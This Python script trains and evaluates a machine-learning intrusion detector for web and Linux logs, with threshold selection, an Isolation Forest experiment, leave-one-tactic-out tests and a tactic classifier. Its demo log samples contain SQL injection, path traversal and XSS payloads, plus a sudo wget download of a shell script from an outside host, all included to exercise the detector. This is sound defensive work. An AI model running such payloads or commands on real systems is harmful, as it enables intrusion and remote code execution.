"""Train the final detector and run the experiments that justify it.

Final detector (saved to artifacts/hybrid_model.joblib)
  * Extra Trees (same settings as train.py) with two threshold sets chosen on validation:
    balanced (best F1) and sensitive (highest recall with precision >= SENSITIVE_MIN_PRECISION)
  * 404-burst scan rule (src/hybrid.py)
  * Extra Trees tactic classifier on attack events (ATT&CK primary tactic)
Experiments (artifacts/hybrid_metrics.json)
  * Isolation Forest stage per log family, fitted on training background only - evaluated, then removed
  * leave-one-tactic-out: hide one tactic from training, measure how much of it is still caught
  * full web system with the scan rule replayed over real traffic
  * line-level vs attack-step-level false negatives, balanced vs sensitive thresholds
  * tactic classifier vs a per-family majority baseline
"""
import bootstrap
import collections
import datetime
import json
import time
from pathlib import Path

import joblib
import numpy as np
import sklearn
from sklearn.ensemble import ExtraTreesClassifier, IsolationForest
from sklearn.metrics import confusion_matrix, f1_score

from src.evaluation import capture_units, expand
from src.features import FAMILIES, FEATURE_NAMES, SCHEMA_VERSION, extract_features
from src.hybrid import anomaly_scores, predict_documents, score_matrix
from src.pipeline import grouped_arrays, load_groups, masks
from src.models import FeatureSubset
from src.tactics import OTHER, primary_tactic, tactic_units
from train import MODEL_EXCLUDED, candidate_models, equal_family_weights, select_thresholds

ROOT = Path(__file__).resolve().parent
ANOMALY_QUANTILE = 0.99          # accept ~1% extra false alarms on background per family
MIN_TACTIC_TRAIN_RECORDS = 25    # rarer tactics are merged into "Other"
LOTO_MIN_HELD_OUT = 40           # leave-one-tactic-out needs this many val+test records to be meaningful
SENSITIVE_MIN_PRECISION = 0.90   # sensitive mode: lowest validation precision still accepted
SENSITIVE_GRID = tuple(round(t, 2) for t in np.arange(0.05, 0.96, 0.05))

DEMO_DOCUMENTS = [
    {"name": "access.log", "text": "\n".join([
        '192.0.2.10 - - [23/Mar/2021:10:30:00 +0000] "GET /admin.php?id=1%27%20OR%201=1 HTTP/1.1" 200 450 "-" "curl/7.68.0"',
        '192.0.2.10 - - [23/Mar/2021:10:30:02 +0000] "GET /index.php?page=../../../../etc/passwd HTTP/1.1" 200 1200 "-" "curl/7.68.0"',
        '192.0.2.10 - - [23/Mar/2021:10:30:03 +0000] "GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1" 200 512 "-" "Mozilla/5.0"',
        '198.51.100.7 - - [23/Mar/2021:10:31:00 +0000] "GET /about.html HTTP/1.1" 200 3400 "-" "Mozilla/5.0"',
    ])},
    {"name": "auth.log", "text": "\n".join([
        "Mar 23 10:30:00 server sshd[1234]: Failed password for root from 192.0.2.55 port 44322 ssh2",
        "Mar 23 10:30:05 server sshd[1240]: Accepted publickey for student from 192.0.2.20 port 2200 ssh2",
        "Mar 23 10:31:00 server sudo:   student : TTY=pts/0 ; PWD=/home/student ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.9/x.sh",
    ])},
    {"name": "syslog", "text": "\n".join([
        "Mar 23 10:30:01 server CRON[2201]: (root) CMD (/tmp/.x/update.sh >/dev/null 2>&1)",
        "Mar 23 10:30:09 server systemd[1]: Started Daily apt download activities.",
    ])},
]


def weighted_quantile(values, weights, quantile):
    order = np.argsort(values)
    cumulative = np.cumsum(weights[order]) / weights.sum()
    return float(values[order][np.searchsorted(cumulative, quantile)])


def rates(targets, predicted, weights):
    tp = weights[(predicted == 1) & (targets == 1)].sum()
    fp = weights[(predicted == 1) & (targets == 0)].sum()
    fn = weights[(predicted == 0) & (targets == 1)].sum()
    tn = weights[(predicted == 0) & (targets == 0)].sum()
    return {
        "precision": float(tp / max(1, tp + fp)), "recall": float(tp / max(1, tp + fn)),
        "f1": float(2 * tp / max(1, 2 * tp + fp + fn)), "false_positive_rate": float(fp / max(1, fp + tn)),
        "false_alarms": int(fp), "missed_attacks": int(fn),
    }


def fit_anomaly(groups):
    train_x, train_y, train_w, _ = grouped_arrays(groups, "train")
    valid_x, valid_y, valid_w, _ = grouped_arrays(groups, "validation")
    columns = np.asarray([i for i, name in enumerate(FEATURE_NAMES) if name not in MODEL_EXCLUDED])
    detectors = {}
    for family in FAMILIES:
        fit_mask = masks(train_x)[family] & (train_y == 0)
        forest = IsolationForest(n_estimators=300, max_samples=min(256, int(fit_mask.sum())), random_state=42, n_jobs=2)
        forest.fit(train_x[fit_mask][:, columns], sample_weight=train_w[fit_mask])
        detector = {"model": forest, "columns": columns, "quantile": ANOMALY_QUANTILE,
                    "background_fit_records": int(train_w[fit_mask].sum())}
        valid_mask = masks(valid_x)[family] & (valid_y == 0)
        detector["threshold"] = weighted_quantile(anomaly_scores(detector, valid_x[valid_mask]), valid_w[valid_mask], ANOMALY_QUANTILE)
        detectors[family] = detector
    return detectors


def held_out_comparison(bundle, groups):
    x, y, w, _ = grouped_arrays(groups, "test")
    families = np.asarray([next(f for f, m in masks(x[i:i + 1]).items() if m[0]) for i in range(len(x))])
    supervised, _, verdict = score_matrix(bundle, x, families)
    known = (verdict == 1).astype(int)
    hybrid = (verdict != 0).astype(int)
    result = {}
    for family in FAMILIES:
        m = families == family
        result[family] = {"supervised_only": rates(y[m], known[m], w[m]), "hybrid": rates(y[m], hybrid[m], w[m]),
                          "caught_only_by_anomaly": int(w[m & (verdict == 2) & (y == 1)].sum())}
    for key in ("supervised_only", "hybrid"):
        result.setdefault("macro_f1", {})[key] = float(np.mean([result[f][key]["f1"] for f in FAMILIES]))
    return result


def web_attack_breakdown(bundle, groups):
    """Held-out web recall per reference label, plus F1 when directory-scan rows (only detectable by the
    404-burst rule, not per line) are set aside."""
    detail = collections.defaultdict(lambda: [0, 0])
    values, targets, weights = [], [], []
    threshold = bundle["supervised"]["thresholds"]["apache_access"]
    for group in groups:
        if group["split"] != "test" or group["log_type"] != "apache_access":
            continue
        vector = [group["features"][name] for name in FEATURE_NAMES]
        hit = bundle["supervised"]["model"].predict_proba([vector])[0, 1] >= threshold
        scan = 0
        for key, count in group.get("label_counts", {}).items():
            detail[key][0] += int(hit) * count
            detail[key][1] += count
            scan += count if key == "dir_scan_go" else 0
        for target, count in ((0, group["counts"][0]), (1, group["counts"][1] - scan)):
            if count:
                values.append(int(hit))
                targets.append(target)
                weights.append(count)
    result = rates(np.asarray(targets), np.asarray(values), np.asarray(weights, dtype=float))
    return {"recall_by_label": {k: {"caught": v[0], "total": v[1]} for k, v in sorted(detail.items())},
            "without_directory_scans": result}


def web_system_evaluation(bundle, root, manifest):
    """Score the full web pipeline (model OR anomaly OR 404-burst rule) on held-out web captures.

    The rule needs the surrounding traffic, so every web line of each test capture (selected or not) is
    replayed in time order; only the selected, labelled lines are scored. Also reports how many lines of
    ordinary traffic the rule flags across all web captures (its false-alarm load)."""
    from src.hybrid import scan_bursts
    from src.normalizer import parse_line
    from src.pipeline import read_jsonl
    captures = collections.defaultdict(list)
    for row in read_jsonl(Path(root) / "data" / manifest["records_path"]):
        if row["log_type"] != "apache_access":
            continue
        try:
            event = parse_line(row["raw_line"], row["source_file"], row["line_number"], year=row["year"], format=row["log_type"])
        except ValueError:
            continue
        captures[row["capture"]].append((row, event))
    totals = collections.Counter()
    targets, model_hit, anomaly_hit, rule_hit = [], [], [], []
    detector = bundle["anomaly"]["apache_access"]
    threshold = bundle["supervised"]["thresholds"]["apache_access"]
    for capture, items in captures.items():
        events = [event for _, event in items]
        flagged = scan_bursts(events)
        totals["traffic_lines"] += len(events)
        totals["traffic_lines_flagged_by_rule"] += len(flagged)
        selected = [i for i, (row, _) in enumerate(items) if row.get("selected_for_model") and row["split"] == "test"]
        if not selected:
            continue
        x = np.asarray([[extract_features(items[i][1])[name] for name in FEATURE_NAMES] for i in selected])
        model_hit += list(bundle["supervised"]["model"].predict_proba(x)[:, 1] >= threshold)
        anomaly_hit += list(anomaly_scores(detector, x) >= detector["threshold"])
        rule_hit += [i in flagged for i in selected]
        targets += [items[i][0]["reference_target"] for i in selected]
    y, m, a, r = (np.asarray(v, dtype=int) for v in (targets, model_hit, anomaly_hit, rule_hit))
    ones = np.ones(len(y))
    result = {
        "test_lines": int(len(y)), "test_attacks": int(y.sum()),
        "model_only": rates(y, m, ones), "model_plus_rule": rates(y, m | r, ones),
        "model_rule_anomaly": rates(y, m | r | a, ones),
        "rule_only": rates(y, r, ones),
        "traffic_lines": totals["traffic_lines"], "traffic_lines_flagged_by_rule": totals["traffic_lines_flagged_by_rule"],
    }
    return result


def leave_one_tactic_out(groups, bundle, spec):
    """Simulate a zero-day: the supervised model never sees one tactic; Isolation Forest is unchanged."""
    evaluation = collections.defaultdict(float)
    for group in groups:
        if group["split"] in ("validation", "test"):
            for key, count in group.get("label_counts", {}).items():
                evaluation[(group["log_type"], primary_tactic(key))] += count
    rows = []
    for (family, tactic), held_count in sorted(evaluation.items()):
        if held_count < LOTO_MIN_HELD_OUT or tactic == OTHER:
            continue
        values, targets, weights = [], [], []
        for group in groups:
            if group["split"] != "train":
                continue
            attack = sum(c for k, c in group.get("label_counts", {}).items() if primary_tactic(k) != tactic)
            vector = [group["features"][name] for name in FEATURE_NAMES]
            for target, count in enumerate((group["counts"][0], attack)):
                if count:
                    values.append(vector)
                    targets.append(target)
                    weights.append(count)
        x, y, w = np.asarray(values), np.asarray(targets), np.asarray(weights, dtype=float)
        removed = sum(c for g in groups if g["split"] == "train" for k, c in g.get("label_counts", {}).items()
                      if primary_tactic(k) == tactic and g["log_type"] == family)
        if removed == 0:
            continue
        model = spec["build"]()
        model.fit(x, y, sample_weight=equal_family_weights(x, w))
        held_x, held_w = [], []
        for group in groups:
            if group["split"] in ("validation", "test") and group["log_type"] == family:
                count = sum(c for k, c in group.get("label_counts", {}).items() if primary_tactic(k) == tactic)
                if count:
                    held_x.append([group["features"][name] for name in FEATURE_NAMES])
                    held_w.append(count)
        held_x, held_w = np.asarray(held_x), np.asarray(held_w, dtype=float)
        threshold = bundle["supervised"]["thresholds"][family]
        blind = model.predict_proba(held_x)[:, 1] >= threshold
        seen = bundle["supervised"]["model"].predict_proba(held_x)[:, 1] >= threshold
        detector = bundle["anomaly"][family]
        anomalous = anomaly_scores(detector, held_x) >= detector["threshold"]
        rows.append({
            "family": family, "held_out_tactic": tactic, "held_out_records": int(held_w.sum()),
            "removed_training_records": int(removed),
            "recall_supervised_trained_on_it": float(held_w[seen].sum() / held_w.sum()),
            "recall_supervised_blind": float(held_w[blind].sum() / held_w.sum()),
            "recall_anomaly_only": float(held_w[anomalous].sum() / held_w.sum()),
            "recall_hybrid_blind": float(held_w[blind | anomalous].sum() / held_w.sum()),
        })
        r = rows[-1]
        print(f"  LOTO {family:<14} {tactic:<22} n={r['held_out_records']:4d}  trained {r['recall_supervised_trained_on_it']:.2f}"
              f"  blind {r['recall_supervised_blind']:.2f}  IF {r['recall_anomaly_only']:.2f}  hybrid {r['recall_hybrid_blind']:.2f}", flush=True)
    return rows


def train_tactic_model(groups):
    train_x, train_t, train_w, train_f = tactic_units(groups, {"train"})
    totals = collections.Counter()
    for tactic, weight in zip(train_t, train_w):
        totals[tactic] += weight
    kept = sorted(t for t, c in totals.items() if c >= MIN_TACTIC_TRAIN_RECORDS and t != OTHER)
    collapse = np.vectorize(lambda t: t if t in kept else OTHER)
    model = FeatureSubset(ExtraTreesClassifier(n_estimators=300, max_features="sqrt", class_weight="balanced", random_state=42, n_jobs=2), MODEL_EXCLUDED)
    model.fit(train_x, collapse(train_t), sample_weight=train_w)
    majority = {}
    for family in FAMILIES:
        counter = collections.Counter()
        for t, w, f in zip(collapse(train_t), train_w, train_f):
            if f == family:
                counter[t] += w
        majority[family] = counter.most_common(1)[0][0]
    report = {"classes": [str(c) for c in model.classes_], "train_records_per_class": {k: int(v) for k, v in totals.items()},
              "min_train_records": MIN_TACTIC_TRAIN_RECORDS}
    for split in ("validation", "test"):
        x, t, w, f = tactic_units(groups, {split})
        truth = collapse(t)
        predicted = model.predict(x)
        baseline = np.asarray([majority[family] for family in f])
        present = sorted(set(truth))
        yy, pp, bb = expand(truth, predicted, baseline, weights=w)
        labels = sorted(set(present) | set(model.classes_))
        report[split] = {
            "records": int(w.sum()), "accuracy": float((yy == pp).mean()),
            "macro_f1_present_classes": float(f1_score(yy, pp, labels=present, average="macro", zero_division=0)),
            "per_class_f1": dict(zip(present, map(float, f1_score(yy, pp, labels=present, average=None, zero_division=0)))),
            "support": {c: int((yy == c).sum()) for c in present},
            "baseline_family_majority_accuracy": float((yy == bb).mean()),
            "baseline_family_majority_macro_f1": float(f1_score(yy, bb, labels=present, average="macro", zero_division=0)),
            "confusion_labels": labels,
            "confusion_matrix": confusion_matrix(yy, pp, labels=labels).tolist(),
        }
    return model, report


def sensitive_thresholds(model, groups, balanced):
    """Linux: the lowest threshold whose validation precision is still >= SENSITIVE_MIN_PRECISION.
    Web keeps its balanced threshold: with the scan rule it already misses ~1%, and a lower web threshold
    only adds false alarms on ordinary pages."""
    x, y, w, _ = grouped_arrays(groups, "validation")
    scores = model.predict_proba(x)[:, 1]
    chosen = {"apache_access": balanced["apache_access"]}
    for family, mask in masks(x).items():
        if family == "apache_access":
            continue
        candidates = [t for t in SENSITIVE_GRID
                      if rates(y[mask], (scores[mask] >= t).astype(int), w[mask])["precision"] >= SENSITIVE_MIN_PRECISION]
        chosen[family] = float(min(candidates)) if candidates else 0.5
    return chosen


def operating_points(bundle, groups):
    """Held-out line-level rates for both threshold sets (per-line model only, no scan rule)."""
    x, y, w, _ = grouped_arrays(groups, "test")
    scores = bundle["supervised"]["model"].predict_proba(x)[:, 1]
    result = {}
    for mode, key in (("balanced", "thresholds"), ("sensitive", "sensitive_thresholds")):
        result[mode] = {}
        for family, mask in masks(x).items():
            t = bundle["supervised"][key][family]
            r = rates(y[mask], (scores[mask] >= t).astype(int), w[mask])
            r["threshold"] = t
            r["false_negative_rate"] = 1 - r["recall"]
            result[mode][family] = r
    return result


def step_level_recall(bundle, groups, split="test", mode_key="thresholds"):
    """An attack step = (capture, reference label set). It counts as detected if at least one of its lines
    is flagged - the unit an analyst actually investigates. Linux only; web scans are covered by the rule."""
    result = {}
    for family in ("linux_auth", "linux_syslog"):
        threshold = bundle["supervised"][mode_key][family]
        seen, hit = set(), set()
        for group in groups:
            if group["split"] != split or group["log_type"] != family or not group.get("step_counts"):
                continue
            flagged = bundle["supervised"]["model"].predict_proba([[group["features"][n] for n in FEATURE_NAMES]])[0, 1] >= threshold
            for step in group["step_counts"]:
                seen.add(step)
                if flagged:
                    hit.add(step)
        result[family] = {"steps": len(seen), "detected": len(hit), "missed": sorted(seen - hit)}
    return result


def run(root=ROOT):
    root = Path(root)
    started = time.perf_counter()
    groups, audit, manifest = load_groups(root)
    spec = candidate_models()["extra_trees"]
    train_x, train_y, train_w, _ = grouped_arrays(groups, "train")
    valid_x, valid_y, valid_w, _ = grouped_arrays(groups, "validation")
    supervised = spec["build"]()
    supervised.fit(train_x, train_y, sample_weight=equal_family_weights(train_x, train_w))
    thresholds, _ = select_thresholds(valid_y, supervised.predict_proba(valid_x)[:, 1], valid_w, masks(valid_x))
    sensitive = sensitive_thresholds(supervised, groups, thresholds)
    print("Extra Trees thresholds  balanced:", thresholds, "  sensitive:", sensitive, flush=True)
    tactic_model, tactic_report = train_tactic_model(groups)
    print(f"Tactic classes: {tactic_report['classes']}", flush=True)
    bundle = {
        "kind": "detector", "feature_names": FEATURE_NAMES, "feature_schema": SCHEMA_VERSION, "scope": list(FAMILIES),
        "supervised": {"model": supervised, "label": spec["label"], "parameters": spec["parameters"],
                       "thresholds": thresholds, "sensitive_thresholds": sensitive,
                       "sensitive_min_precision": SENSITIVE_MIN_PRECISION},
        "tactic": {"model": tactic_model, "classes": tactic_report["classes"]},
        "dataset_name": manifest["name"],
    }

    points = operating_points(bundle, groups)
    print("Held-out line-level results (per-line model; web scans are handled by the rule below):", flush=True)
    for mode in ("balanced", "sensitive"):
        for family in FAMILIES:
            r = points[mode][family]
            print(f"  {mode:<9} {family:<14} threshold {r['threshold']:.2f}  precision {r['precision']:.3f}  recall {r['recall']:.3f}"
                  f"  FNR {r['false_negative_rate']:.3f}  FPR {r['false_positive_rate']:.3f}", flush=True)
    steps = {mode: step_level_recall(bundle, groups, "test", key) for mode, key in (("balanced", "thresholds"), ("sensitive", "sensitive_thresholds"))}
    steps["balanced_validation"] = step_level_recall(bundle, groups, "validation", "thresholds")
    for family in ("linux_auth", "linux_syslog"):
        s = steps["balanced"][family]
        print(f"  attack steps with >=1 alert ({family}, test, balanced): {s['detected']}/{s['steps']}  missed {s['missed']}", flush=True)

    # Isolation Forest experiment: built, measured, and kept out of the saved detector.
    anomaly = fit_anomaly(groups)
    experiment = dict(bundle, anomaly=anomaly)
    print("Isolation Forest experiment thresholds:", {f: round(d["threshold"], 4) for f, d in anomaly.items()}, flush=True)
    held_out = held_out_comparison(experiment, groups)
    print(f"  held-out macro F1  without IF {held_out['macro_f1']['supervised_only']:.4f}  with IF {held_out['macro_f1']['hybrid']:.4f}", flush=True)
    for family in FAMILIES:
        s, h = held_out[family]["supervised_only"], held_out[family]["hybrid"]
        print(f"  {family:<14} recall {s['recall']:.3f} -> {h['recall']:.3f}   FPR {s['false_positive_rate']:.3f} -> {h['false_positive_rate']:.3f}"
              f"   F1 {s['f1']:.3f} -> {h['f1']:.3f}", flush=True)
    web = web_attack_breakdown(bundle, groups)
    w = web["without_directory_scans"]
    print(f"Web attacks excluding directory scans: precision {w['precision']:.3f} recall {w['recall']:.3f} F1 {w['f1']:.3f}", flush=True)
    print("  per label:", {k: f"{v['caught']}/{v['total']}" for k, v in web["recall_by_label"].items()}, flush=True)
    system = web_system_evaluation(experiment, root, manifest)
    print(f"Full web system on held-out test ({system['test_lines']} lines, {system['test_attacks']} attacks), scan rule replayed over real traffic:", flush=True)
    for key, label in (("model_only", "model only"), ("rule_only", "scan rule only"), ("model_plus_rule", "model + scan rule"),
                       ("model_rule_anomaly", "model + rule + Isolation Forest")):
        s = system[key]
        print(f"  {label:<32} precision {s['precision']:.3f}  recall {s['recall']:.3f}  F1 {s['f1']:.3f}  false alarms {s['false_alarms']}", flush=True)
    print(f"  rule fired on {system['traffic_lines_flagged_by_rule']:,} of {system['traffic_lines']:,} web lines across all captures", flush=True)
    print("Leave-one-tactic-out (zero-day simulation):", flush=True)
    loto = leave_one_tactic_out(groups, experiment, spec)
    for split in ("validation", "test"):
        r = tactic_report[split]
        print(f"Tactic {split}: accuracy {r['accuracy']:.3f} (family-majority baseline {r['baseline_family_majority_accuracy']:.3f}), "
              f"macro F1 {r['macro_f1_present_classes']:.3f} (baseline {r['baseline_family_majority_macro_f1']:.3f})", flush=True)
    demo = predict_documents(bundle, DEMO_DOCUMENTS)
    demo_rows = [{"line": p["event"]["raw_line"], "verdict": p["verdict"], "attack_score": round(p["attack_score"], 4),
                  "tactic": p["tactic"]} for p in demo["predictions"]]
    print("Demo lines:", flush=True)
    for row in demo_rows:
        print(f"  {row['verdict']:<14} atk={row['attack_score']:.2f} {row['tactic'] or '':<20} {row['line'][:90]}", flush=True)
    joblib.dump(bundle, root / "artifacts" / "hybrid_model.joblib", compress=3)
    report = {
        "trained_at_utc": datetime.datetime.now(datetime.timezone.utc).isoformat(), "sklearn_version": sklearn.__version__,
        "seconds": round(time.perf_counter() - started, 2),
        "supervised_thresholds": thresholds, "sensitive_thresholds": sensitive, "sensitive_min_precision": SENSITIVE_MIN_PRECISION,
        "operating_points": points, "attack_steps": steps,
        "isolation_forest_experiment": {
            "anomaly_quantile": ANOMALY_QUANTILE, "thresholds": {f: d["threshold"] for f, d in anomaly.items()},
            "held_out": held_out, "leave_one_tactic_out": loto,
        },
        "web_breakdown": web, "web_system": system, "tactic": tactic_report, "demo": demo_rows,
    }
    (root / "artifacts" / "hybrid_metrics.json").write_text(json.dumps(report, indent=2), encoding="utf-8")
    return report


if __name__ == "__main__":
    run()
